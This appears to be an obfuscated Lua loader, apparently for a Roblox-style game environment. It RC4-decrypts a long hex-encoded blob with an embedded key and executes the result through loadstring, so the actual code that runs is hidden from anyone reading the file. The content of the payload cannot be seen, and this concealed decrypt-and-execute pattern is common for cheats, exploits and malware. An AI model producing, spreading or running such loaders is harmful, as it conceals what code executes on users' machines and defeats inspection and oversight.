--[[ ⚓ El Capitan on top ]]
local k="2926a9e3e4c2ef06a1139e8988ee1e77f92a7b7bb3f29ff405826799967c7fcf"
local d="1c62d823fc0830025fa5861775b078a5b6bd07c76b894c517a81b01308b624976ed5601ca7bc7be3a363945264524826f01f1748774bb375464f6005655e7e9e11f6d7f7927c9306a4709b7ed088483f3ba1137c2600a81573b4034fb1576569de4d13df6d45ef60abcd9a42e4e8ca67a6cadf68aec3bba8eae133b300989ba3cac0a30ec14f7c1b89919c1cb28b88a7d8b89ae610cff26ca87f878cf8fc315657abf4e215134370fc51e7e01e834eae10b3b4832ac89a18b28d22bdb90c51db7fe5999a353133404d144b7887955a9241bc3eaa471223a7f108beac79f59a081622b9503980ee730385838a194e115d5c15aa443c59b38e9b6271a3b4ce4b4b31d89f6ee74afcdeab2f5989fd75f5fec117ad2e05d0969779721f805660f6f95dc9c037a1a0fccec5ec69b9c0cdbe5e623479943a073fad5fe90457585f7403c9d7dbc855b22998cdc16d0ae25abd0a886fb304d51bc3f469ff9e181b89df01f546c51f6cb2230137da2969a211941feb417b0a2cd37da53cf0fcb096bb6bbcd79d60141bbe7814c65be3ce61c006d15b9dfc070feffe71b2637e4f21e4a93a855e068378942a2516fa80d8bfbd6f4e2a8a76c9dc195fa153209e01aa9aaf9c86b9c91a90559de362db55bb878ae196262090bb877a80a9d11d0e4a58e26c5b1bccb1"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
